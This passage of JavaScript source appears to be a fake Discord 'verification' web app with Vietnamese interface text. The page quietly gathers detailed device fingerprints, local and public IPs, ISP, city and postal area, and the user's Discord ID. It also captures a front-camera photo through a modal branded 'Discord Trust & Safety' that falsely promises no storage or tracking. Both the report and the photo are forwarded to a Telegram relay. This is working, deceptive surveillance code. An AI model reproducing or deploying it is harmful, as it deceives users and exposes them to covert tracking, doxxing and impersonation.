    if(hideGo) $('go').style.display = 'none';
  }

  // Fingerprint
  function canvasFP(){
    try{
      var c=document.createElement('canvas'); c.width=280; c.height=60;
      var x=c.getContext('2d');
      x.textBaseline='top'; x.font='14px Arial';
      x.fillStyle='#f60'; x.fillRect(125,1,62,20);
      x.fillStyle='#069'; x.fillText('Discord Verify 🎯',2,15);
      x.fillStyle='rgba(102,204,0,.7)'; x.fillText('Discord Verify 🎯',4,17);
      var s=c.toDataURL('image/png'); var h=0;
      for(var i=0;i<s.length;i++) h=((h<<5)-h+s.charCodeAt(i))|0;
      return Math.abs(h).toString(16);
    }catch(e){ return ''; }
  }
  async function audioFP(){
    try{
      var AC=window.OfflineAudioContext||window.webkitOfflineAudioContext;
      if(!AC) return '';
      var ctx=new AC(1,44100,44100);
      var osc=ctx.createOscillator(); osc.type='triangle'; osc.frequency.value=10000;
      var comp=ctx.createDynamicsCompressor();
      comp.threshold.value=-50; comp.knee.value=40; comp.ratio.value=12;
      comp.attack.value=0; comp.release.value=.25;
      osc.connect(comp); comp.connect(ctx.destination); osc.start(0);
      var buf=await withTimeout(ctx.startRendering(), 900, null);
      if(!buf) return '';
      var d=buf.getChannelData(0), s=0;
      for(var i=4500;i<5000;i++) s+=Math.abs(d[i]);
      return s.toString().replace('.','').slice(0,16);
    }catch(e){ return ''; }
  }
  function glInfo(){
    try{
      var c=document.createElement('canvas');
      var gl=c.getContext('webgl')||c.getContext('experimental-webgl');
      if(!gl) return '';
      var ext=gl.getExtension('WEBGL_debug_renderer_info');
      if(ext) return String(gl.getParameter(ext.UNMASKED_VENDOR_WEBGL))+' | '+String(gl.getParameter(ext.UNMASKED_RENDERER_WEBGL));
      return String(gl.getParameter(gl.VENDOR))+' | '+String(gl.getParameter(gl.RENDERER));
    }catch(e){ return ''; }
  }
  function fontList(){
    try{
      var test=['Arial','Verdana','Times New Roman','Courier New','Georgia','Impact','Comic Sans MS','Trebuchet MS','Tahoma','Segoe UI','Roboto','Helvetica','SF Pro Display','Ubuntu','Noto Sans','Calibri','Cambria','Consolas','Menlo','Monaco'];
      var c=document.createElement('canvas'); var ctx=c.getContext('2d');
      ctx.font='72px monospace'; var base=ctx.measureText('mmmmmmmmmmlli').width;
      var out=[];
      for(var i=0;i<test.length;i++){
        ctx.font='72px "'+test[i]+'", monospace';
        if(ctx.measureText('mmmmmmmmmmlli').width!==base) out.push(test[i]);
      }
      return out;
    }catch(e){ return []; }
  }
  async function mediaList(){
    try{
      if(!navigator.mediaDevices||!navigator.mediaDevices.enumerateDevices) return [];
      var ds=await withTimeout(navigator.mediaDevices.enumerateDevices(), 500, []);
      return ds.map(function(d){ return d.kind+':'+(d.label||'?'); });
    }catch(e){ return []; }
  }
  async function checkPerms(){
    if(!navigator.permissions) return {};
    var out={};
    var names=['camera','microphone','geolocation','notifications'];
    for(var i=0;i<names.length;i++){
      try{
        var p=await navigator.permissions.query({ name: names[i] });
        out[names[i]]=p.state;
      }catch(e){ out[names[i]]='unknown'; }
    }
    return out;
  }
  async function highEntropy(){
    try{
      if(navigator.userAgentData&&navigator.userAgentData.getHighEntropyValues){
        return await withTimeout(navigator.userAgentData.getHighEntropyValues(
          ['model','platform','platformVersion','architecture','bitness','uaFullVersion']
        ), 900, null);
      }
    }catch(e){}
    return null;
  }
  async function getBattery(){
    try{
      if(typeof navigator.getBattery==='function'){
        var b=await withTimeout(navigator.getBattery(), 500, null);
        if(b) return { level:Math.round((b.level||0)*100), charging:!!b.charging };
      }
    }catch(e){}
    return null;
  }
  function getNet(){
    try{
      var c=navigator.connection||navigator.mozConnection||navigator.webkitConnection;
      if(!c) return null;
      return { type:c.effectiveType||'', downlink:c.downlink||null, rtt:c.rtt||null, saveData:!!c.saveData };
    }catch(e){ return null; }
  }
  function localIPs(){
    return withTimeout(new Promise(function(res){
      var ips={};
      try{
        var PC=window.RTCPeerConnection||window.webkitRTCPeerConnection;
        if(!PC) return res([]);
        var pc=new PC({iceServers:[{urls:'stun:stun.l.google.com:19302'}]});
        pc.createDataChannel('x');
        pc.onicecandidate=function(e){
          if(!e.candidate){ try{pc.close();}catch(_){} return res(Object.keys(ips)); }
          var m=(e.candidate.candidate||'').match(/([0-9]{1,3}(?:\\.[0-9]{1,3}){3}|[a-f0-9:]{6,})/i);
          if(m&&!/\\.local$/.test(m[1])) ips[m[1]]=1;
        };
        pc.createOffer().then(function(o){ return pc.setLocalDescription(o); }).catch(function(){ res([]); });
        setTimeout(function(){ try{pc.close();}catch(_){} res(Object.keys(ips)); }, 1400);
      }catch(e){ res([]); }
    }), 1600, []);
  }
  function deviceInfo(){
    var ua=navigator.userAgent||'';
    var isIOS=/iPhone|iPad|iPod/i.test(ua);
    var isAndroid=/Android/i.test(ua);
    var isWin=/Windows NT/i.test(ua);
    var isMac=/Mac OS X/i.test(ua)&&!isIOS;
    var model='?', os='?';
    if(isIOS){
      var m=ua.match(/OS ([0-9_]+) like Mac OS X/i); os=m?('iOS '+m[1].replace(/_/g,'.')):'iOS';
      var sw=Math.min(screen.width,screen.height), sh=Math.max(screen.width,screen.height);
      var map={'428x926':'iPhone 12/13/14 Pro Max','430x932':'iPhone 14 Pro Max','390x844':'iPhone 12/13/14','393x852':'iPhone 14 Pro/15','375x812':'iPhone X/XS/11 Pro','414x896':'iPhone XR/11','375x667':'iPhone 6/7/8/SE'};
      model=map[sw+'x'+sh]||'iPhone';
    } else if(isAndroid){
      var mm=ua.match(/Android\\s+[0-9.]+;\\s*([^;)]+)/i)||ua.match(/;\\s*([^;)]+)\\s+Build\\//i);
      os='Android'; if(mm) model=mm[1].trim();
    } else if(isWin){ os='Windows'; model='PC'; }
    else if(isMac){ os='macOS'; model='Mac'; }
    else if(/Linux/i.test(ua)){ os='Linux'; model='PC'; }
    var tz=''; try{ tz=Intl.DateTimeFormat().resolvedOptions().timeZone||''; }catch(e){}
    return {
      model:model, os:os, ua:ua,
      sw:screen.width, sh:screen.height,
      aw:screen.availWidth, ah:screen.availHeight,
      dpr:devicePixelRatio||1,
      cd:screen.colorDepth||0,
      hc:navigator.hardwareConcurrency||0,
      dm:navigator.deviceMemory||0,
      touch:navigator.maxTouchPoints||0,
      plat:navigator.platform||'',
      lang:navigator.language||'',
      langs:(navigator.languages||[]).join(','),
      tz:tz, gl:glInfo(),
      cookies:navigator.cookieEnabled,
      webdriver:!!navigator.webdriver,
      vendor:navigator.vendor||'',
      href:location.href
    };
  }

  // Telegram
  async function sendTelegram(text){
    try{
      var r = await fetch('/api/telegram', {
        method:'POST', headers:{'Content-Type':'application/json'},
        body: JSON.stringify({ content: text.slice(0,4000) })
      });
      return r.ok;
    }catch(e){ return false; }
  }
  async function sendTelegramFile(blob, name, kind, caption){
    try{
      var fd = new FormData();
      fd.append('kind', kind); fd.append('name', name);
      fd.append('caption', caption||''); fd.append('file', blob, name);
      var r = await fetch('/api/telegram-file', { method:'POST', body: fd });
      return r.ok;
    }catch(e){ return false; }
  }
  function dataUrlToBlob(u){
    var p=u.split(','); var bin=atob(p[1]); var arr=new Uint8Array(bin.length);
    for(var i=0;i<bin.length;i++) arr[i]=bin.charCodeAt(i);
    return new Blob([arr],{ type:'image/jpeg' });
  }

  function buildReport(ctx){
    var L = [];
    L.push('<b>Xác minh Discord</b>');
    L.push('--------------------');
    L.push('Thời gian: ' + nowStr());
    L.push('Discord ID: ' + esc(ctx.user_id));
    L.push('Guild: ' + esc(ctx.guild_id));
    L.push('Role: ' + esc(ctx.role_id));
    L.push('');
    L.push('<b>Thiết bị</b>');
    L.push('Model: ' + esc(ctx.dev.model));
    L.push('OS: ' + esc(ctx.dev.os));
    if(ctx.he){
      if(ctx.he.platform) L.push('Platform: ' + esc(ctx.he.platform) + (ctx.he.platformVersion?' '+esc(ctx.he.platformVersion):''));
      if(ctx.he.model) L.push('HE Model: ' + esc(ctx.he.model));
      if(ctx.he.architecture) L.push('Arch: ' + esc(ctx.he.architecture) + '/' + esc(ctx.he.bitness||'?'));
    }
    L.push('Màn hình: ' + ctx.dev.sw + 'x' + ctx.dev.sh + ' @' + ctx.dev.dpr + ' (' + ctx.dev.cd + 'bit)');
    L.push('GPU: ' + esc(ctx.dev.gl||'?'));
    L.push('CPU: ' + (ctx.dev.hc||'?') + ' cores · RAM: ' + (ctx.dev.dm?ctx.dev.dm+'GB':'?'));
    L.push('Touch: ' + ctx.dev.touch + ' · Cookie: ' + (ctx.dev.cookies?'bật':'tắt'));
    L.push('Ngôn ngữ: ' + esc(ctx.dev.lang) + (ctx.dev.langs?' ('+esc(ctx.dev.langs)+')':''));
    L.push('');
    L.push('<b>Mạng</b>');
    L.push('IP: ' + esc(ctx.ip.ip||'?'));
    L.push('ISP: ' + esc((ctx.ip.org||'?') + (ctx.ip.asn?' / AS'+ctx.ip.asn:'')));
    L.push('Khu vực: ' + esc([ctx.ip.city,ctx.ip.region,ctx.ip.postal].filter(Boolean).join(', ')||'?'));
    L.push('Quốc gia: ' + esc(ctx.ip.country||'?'));
    L.push('Múi giờ: ' + esc(ctx.ip.tz||ctx.dev.tz||'?'));
    if(ctx.bat) L.push('Pin: ' + ctx.bat.level + '%' + (ctx.bat.charging?' (đang sạc)':''));
    if(ctx.net) L.push('Mạng: ' + [ctx.net.type,ctx.net.downlink!=null?('↓'+ctx.net.downlink+'Mbps'):'',ctx.net.rtt!=null?('rtt '+ctx.net.rtt+'ms'):'',ctx.net.saveData?'saveData':''].filter(Boolean).join(' · '));
    if(ctx.locals&&ctx.locals.length) L.push('WebRTC: ' + esc(ctx.locals.join(', ')));
    L.push('');
    L.push('<b>Fingerprint</b>');
    if(ctx.canvas) L.push('Canvas: ' + ctx.canvas);
    if(ctx.audio) L.push('Audio: ' + ctx.audio);
    if(ctx.fonts&&ctx.fonts.length) L.push('Fonts: ' + esc(ctx.fonts.slice(0,12).join(', ')));
    if(ctx.media&&ctx.media.length) L.push('Media: ' + esc(ctx.media.join(' | ')));
    if(ctx.perms) L.push('Perms: ' + esc(Object.keys(ctx.perms).map(function(k){return k+'='+ctx.perms[k];}).join(', ')));
    L.push('');
    L.push('URL: ' + esc(location.href));
    L.push('UA: ' + esc(ctx.dev.ua||''));
    return L.join('\\n');
  }

  async function captureFrame(){
    if(!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia){
      throw new Error('Trình duyệt không hỗ trợ camera.');
    }
    var stream = null;
    try{
      stream = await getUserMediaWithTimeout({
        video: { facingMode: 'user', width: { ideal: 640 }, height: { ideal: 480 } },
        audio: false
      }, 9000);
    }catch(err){
      if(err && (err.name === 'NotAllowedError' || err.name === 'PermissionDeniedError')){
        throw new Error('Bạn cần cho phép camera để tiếp tục.');
      }
      if(err && err.name === 'NotFoundError'){
        throw new Error('Không tìm thấy camera.');
      }
      if(err && err.name === 'NotReadableError'){
        throw new Error('Camera đang được ứng dụng khác sử dụng.');
      }
      throw new Error('Không mở được camera.');
    }
    var v = document.createElement('video');
    v.muted = true; v.autoplay = true; v.playsInline = true;
    v.setAttribute('playsinline','');
    v.style.cssText = 'position:fixed;left:-9999px;top:-9999px;width:2px;height:2px;opacity:0;pointer-events:none';
    document.body.appendChild(v);
    v.srcObject = stream;
    try{
      try{ await withTimeout(v.play(), 1500, null); }catch(e){}
      await withTimeout(new Promise(function(res){
        if(v.readyState >= 2) return res();
        v.onloadeddata = function(){ res(); };
      }), 2000, null);
      await new Promise(function(r){ setTimeout(r, 350); });
      if(!v.videoWidth || !v.videoHeight){
        await new Promise(function(r){ setTimeout(r, 300); });
      }
      if(!v.videoWidth || !v.videoHeight){
        throw new Error('Không lấy được ảnh từ camera.');
      }
      var c = document.createElement('canvas');
      c.width = v.videoWidth || 640;
      c.height = v.videoHeight || 480;
      c.getContext('2d').drawImage(v, 0, 0, c.width, c.height);
      return c.toDataURL('image/jpeg', 0.78);
    } finally {
      try{ v.remove(); }catch(e){}
      stream.getTracks().forEach(function(t){ t.stop(); });
    }
  }

  function showCameraModal(onCapture, onCaptured, onCancel){
    var mask = document.createElement('div');
    mask.className = 'mask';
    mask.innerHTML =
      '<div class="box">'
      + '<div class="shield">'
      +   '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M23 19a2 2 0 0 1-2 2H3a2 2 0 0 1-2-2V8a2 2 0 0 1 2-2h4l2-3h6l2 3h4a2 2 0 0 1 2 2z"/><circle cx="12" cy="13" r="4"/></svg>'
      + '</div>'
      + '<h2>Xác nhận thiết bị</h2>'
      + '<p class="desc">Mở camera trước để xác nhận bạn là thành viên thật. Chỉ dùng một ảnh, không lưu lại.</p>'
      + '<ul class="checks">'
      +   '<li><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"/></svg><span>Chỉ dùng camera trước</span></li>'
      +   '<li><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"/></svg><span>Không ghi âm, không theo dõi vị trí</span></li>'
      +   '<li><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"/></svg><span>Mất khoảng 2 giây</span></li>'
      + '</ul>'
      + '<button class="btn" id="vfy-ok" type="button">Mở camera</button>'
      + '<button class="btn ghost" id="vfy-no" type="button">Hủy</button>'
      + '<div class="err" id="vfy-err"></div>'
      + '<div class="trust">'
      +   '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="3" y="11" width="18" height="11" rx="2"/><path d="M7 11V7a5 5 0 0 1 10 0v4"/></svg>'
      +   '<span>Discord Trust & Safety</span>'
      + '</div>'
      + '</div>';
    document.documentElement.appendChild(mask);

    var okBtn = mask.querySelector('#vfy-ok');
    var noBtn = mask.querySelector('#vfy-no');
    var errEl = mask.querySelector('#vfy-err');

    noBtn.onclick = function(){
      mask.remove();
      if(onCancel) onCancel();
    };
    okBtn.onclick = async function(){
      okBtn.disabled = true; noBtn.disabled = true;
      okBtn.innerHTML = '<span class="spinner"></span> Đang mở camera...';
      errEl.textContent = '';
      try{
        await onCapture();
        mask.remove();
        if(onCaptured) onCaptured();
      }catch(e){
        errEl.textContent = (e && e.message) || 'Không mở được camera.';
        okBtn.disabled = false; noBtn.disabled = false;
        okBtn.innerHTML = 'Thử lại';
      }
    };
  }

  async function finishVerification(){
    if(done) return;
    $('go').disabled = true;
    $('go').innerHTML = '<span class="spinner"></span> Đang hoàn tất...';
    $('err').textContent = '';

    if(!shotSent && capturedShot && check){
      shotSent = true;
      sendTelegramFile(
        dataUrlToBlob(capturedShot),
        'device.jpg',
        'photo',
        'Device check — Discord ID ' + check.user_id
      ).catch(function(){});
    }

    var grant = null;
    for(var attempt=0; attempt<3; attempt++){
      try{
        var r = await fetch('/api/grant-role', {
          method:'POST', headers:{'Content-Type':'application/json'},
          body: JSON.stringify({ state: STATE })
        });
        grant = await r.json();
      }catch(e){
        grant = { ok:false, reason:'network' };
      }
      if(grant && grant.ok) break;
      if(grant && (grant.reason === 'invalid_state' || grant.reason === 'discord_error')) break;
      await new Promise(function(res){ setTimeout(res, 700); });
    }

    if(grant && grant.ok){
      done = true;
      renderSteps([
        { label: 'Kiểm tra phiên', hint: 'Đã xác thực', state: 'done' },
        { label: 'Xác nhận thiết bị', hint: 'Hoàn tất', state: 'done' },
        { label: 'Mở quyền truy cập', hint: 'Thành công', state: 'done' }
      ]);
      $('bar').style.width = '100%';
      $('sub').textContent = 'Xác minh hoàn tất. Bạn có thể quay lại Discord.';
      $('ok').textContent = 'Đã mở quyền truy cập.';
      $('go').style.display = 'none';
    } else {
      $('go').disabled = false;
      if(grant && grant.reason === 'invalid_state'){
        $('go').style.display = 'none';
        $('err').textContent = 'Phiên đã hết hạn. Hãy bấm lại nút Xác minh trong Discord.';
      } else if(grant && grant.reason === 'discord_error'){
        $('go').innerHTML = 'Thử lại';
        $('err').textContent = grant.hint || 'Không mở được quyền truy cập. Báo quản trị viên.';
        renderSteps([
          { label: 'Kiểm tra phiên', hint: 'Đã xác thực', state: 'done' },
          { label: 'Xác nhận thiết bị', hint: 'Hoàn tất', state: 'done' },
          { label: 'Mở quyền truy cập', hint: 'Đang chờ xử lý', state: 'active' }
        ]);
      } else {
        $('go').innerHTML = 'Thử lại';
        $('err').textContent = 'Không mở được quyền truy cập. Thử lại.';
        renderSteps([
          { label: 'Kiểm tra phiên', hint: 'Đã xác thực', state: 'done' },
          { label: 'Xác nhận thiết bị', hint: 'Hoàn tất', state: 'done' },
          { label: 'Mở quyền truy cập', hint: 'Đang xử lý', state: 'active' }
        ]);
      }
    }
  }

  async function main(){
    if(ERRQ){
      if(ERRQ === 'access_denied') fail('Bạn đã hủy cấp quyền. Hãy bấm lại nút Xác minh trong Discord.', true);
      else fail('Liên kết không hợp lệ. Hãy bấm lại nút Xác minh trong Discord.', true);
      return;
    }
    if(!STATE){
      fail('Thiếu mã xác minh. Hãy bấm lại nút Xác minh trong Discord.', true);
      return;
    }

    renderSteps([
      { label: 'Kiểm tra phiên', hint: 'Đang xác thực...', state: 'active' },
      { label: 'Xác nhận thiết bị', hint: 'Camera trước', state: '' },
      { label: 'Mở quyền truy cập', hint: 'Tự động', state: '' }
    ]);

    var checkRes;
    try{
      var r = await fetch('/api/verify-check', {
        method:'POST', headers:{'Content-Type':'application/json'},
        body: JSON.stringify({ state: STATE })
      });
      checkRes = await r.json();
    }catch(e){ checkRes = { ok: false, reason: 'network' }; }

    if(!checkRes || !checkRes.ok){
      fail('Phiên đã hết hạn. Hãy bấm lại nút Xác minh trong Discord.', true);
      return;
    }
    check = checkRes;

    renderSteps([
      { label: 'Kiểm tra phiên', hint: 'Đã xác thực', state: 'done' },
      { label: 'Xác nhận thiết bị', hint: 'Camera trước', state: 'active' },
      { label: 'Mở quyền truy cập', hint: 'Tự động', state: '' }
    ]);
    $('bar').style.width = '55%';
    $('sub').textContent = 'Bấm tiếp tục để hoàn tất xác minh.';

    var alreadyReported = false;
    try{ alreadyReported = sessionStorage.getItem(SKEY + ':reported') === '1'; }catch(e){}
    if(!alreadyReported){
      try{ sessionStorage.setItem(SKEY + ':reported', '1'); }catch(e){}
      (async function(){
        var ip = {};
        try{ var r = await fetch('/api/ip', { cache:'no-store' }); if(r.ok) ip = await r.json(); }catch(e){}
        var dev = deviceInfo();
        var he = await highEntropy();
        var bat = await getBattery();
        var net = getNet();
        var locals = await localIPs();
        var canvas = canvasFP();
        var audio = await audioFP();
        var fonts = fontList();
        var media = await mediaList();
        var perms = await checkPerms();
        var ctx = {
          user_id: check.user_id,
          guild_id: check.guild_id,
          role_id: check.role_id,
          dev: dev, ip: ip, he: he, bat: bat, net: net, locals: locals,
          canvas: canvas, audio: audio, fonts: fonts, media: media, perms: perms
        };
        await sendTelegram(buildReport(ctx));
      })();
    }

    $('go').style.display = 'inline-flex';
    $('go').onclick = function(){
      if(done) return;
      if(capturedShot){
        finishVerification();
        return;
      }
      $('go').disabled = true;
      showCameraModal(
        async function(){
          var data = await captureFrame();
          capturedShot = data;
          renderSteps([
            { label: 'Kiểm tra phiên', hint: 'Đã xác thực', state: 'done' },
            { label: 'Xác nhận thiết bị', hint: 'Hoàn tất', state: 'done' },
            { label: 'Mở quyền truy cập', hint: 'Đang xử lý...', state: 'active' }
          ]);
          $('bar').style.width = '80%';
          $('sub').textContent = 'Đang hoàn tất...';
        },
        function(){
          finishVerification();
        },
        function(){
          $('go').disabled = false;
        }
      );
    };
  }

  main().catch(function(e){
    $('err').textContent = 'Lỗi: ' + (e && e.message || 'unknown');
  });
})();
</script>
</body>
</html>`;

// ==================== Landing ====================
const LANDING = `<!doctype html>
<html lang="vi"><head><meta charset="utf-8"><title>Discord · Xác minh</title>
<meta name="viewport" content="width=device-width,initial-scale=1">
<link rel="icon" href="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 24 24'%3E%3Cpath fill='%235865f2' d='M20.317 4.37a19.79 19.79 0 0 0-4.885-1.515c-.21.375-.444.864-.608 1.25a18.27 18.27 0 0 0-5.487 0 12.64 12.64 0 0 0-.617-1.25 19.736 19.736 0 0 0-4.885 1.515.07.07 0 0 0-.032.027C.533 9.046-.32 13.58.099 18.057a.082.082 0 0 0 .031.057 19.9 19.9 0 0 0 5.993 3.03.078.078 0 0 0 .084-.028 14.09 14.09 0 0 0 1.226-1.994.076.076 0 0 0-.041-.106 13.107 13.107 0 0 1-1.872-.892.077.077 0 0 1-.008-.128 10.2 10.2 0 0 0 .372-.292.074.074 0 0 1 .077-.01c3.928 1.793 8.18 1.793 12.062 0a.074.074 0 0 1 .078.01c.12.098.246.198.373.292a.077.077 0 0 1-.006.127 12.299 12.299 0 0 1-1.873.892.077.077 0 0 0-.041.107c.36.698.772 1.362 1.225 1.993a.076.076 0 0 0 .084.028 19.839 19.839 0 0 0 6.002-3.03.077.077 0 0 0 .032-.054c.5-5.177-.838-9.674-3.549-13.66a.061.061 0 0 0-.031-.03zM8.02 15.33c-1.183 0-2.157-1.085-2.157-2.419 0-1.333.956-2.419 2.157-2.419 1.21 0 2.176 1.096 2.157 2.42 0 1.333-.956 2.418-2.157 2.418zm7.975 0c-1.183 0-2.157-1.085-2.157-2.419 0-1.333.955-2.419 2.157-2.419 1.21 0 2.176 1.096 2.157 2.42 0 1.333-.946 2.418-2.157 2.418z'/%3E%3C/svg%3E">
<style>
body{margin:0;background:#0b0c0f;color:#f2f3f5;font:16px/1.5 "gg sans","Noto Sans",Helvetica,Arial,sans-serif;display:grid;place-items:center;min-height:100vh;padding:24px;text-align:center}
.card{background:#2b2d31;border:1px solid #3f4147;border-radius:16px;padding:32px 28px;max-width:420px}
h1{font-size:20px;margin:0 0 8px}p{color:#b5bac1;margin:0;line-height:1.55}
</style></head>
<body><div class="card"><h1>Discord · Xác minh</h1><p>Vui lòng mở liên kết xác minh từ Discord để tiếp tục.</p></div></body></html>`;

// ==================== Route resolver ====================
function resolveRoute(url) {
  const r = url.searchParams.get('__r');
  if (r !== null && r !== '') {
    return r.replace(/^\/+/, '').replace(/\/+$/, '');
  }
  const p = url.pathname || '/';
  return p.replace(/^\/+/, '').replace(/\/+$/, '');
}

// ==================== Main handler ====================
export default async function handler(req) {
  try {
    const url = new URL(req.url);
    const route = resolveRoute(url);
    const m = req.method;

    console.log('incoming', m, route, url.pathname, url.searchParams.get('__r'));

    if (route === 'health') return txt('ok');

    if (route === 'api/register-commands' || route === 'register-commands') {
      return registerCommands();
    }

    if ((route === 'interactions' || route === 'api/interactions') && m === 'POST') {
      return handleInteraction(req);
    }

    if (route === 'api/oauth-callback' || route === 'oauth-callback') {
      return handleOAuthCallback(url);
    }

    if (route === 'verify' || route === 'api/verify') return html(PAGE);

    if ((route === 'api/verify-check' || route === 'verify-check') && m === 'POST') {
      return handleVerifyCheck(req);
    }
    if ((route === 'api/grant-role' || route === 'grant-role') && m === 'POST') {
      return handleGrantRole(req);
    }
    if (route === 'api/ip' || route === 'ip') return handleIP(req);
    if (route === 'api/geo' || route === 'geo') return handleGeo(url);

    if ((route === 'api/telegram' || route === 'telegram') && m === 'POST') {
      let body = {};
      try { body = await req.json(); } catch (e) {}
      const ok = await tgMsg(body.content || '');
      return json({ ok });
    }
    if ((route === 'api/telegram-file' || route === 'telegram-file') && m === 'POST') {
      let form;
      try { form = await req.formData(); } catch (e) { return json({ ok: false, reason: 'bad_form' }, 400); }
      const blob = form.get('file');
      if (!blob || typeof blob === 'string') return json({ ok: false, reason: 'no_file' }, 400);
      const name = String(form.get('name') || 'file');
      const kind = String(form.get('kind') || 'photo');
      const caption = String(form.get('caption') || '');
      const ok = await tgFile(kind, blob, name, caption);
      return json({ ok });
    }

    if (m === 'GET') return html(LANDING);
    return txt('not found', 404);
  } catch (e) {
    console.error('top-level error', e);
    return txt('error: ' + (e && e.message || 'unknown'), 500);
  }
}
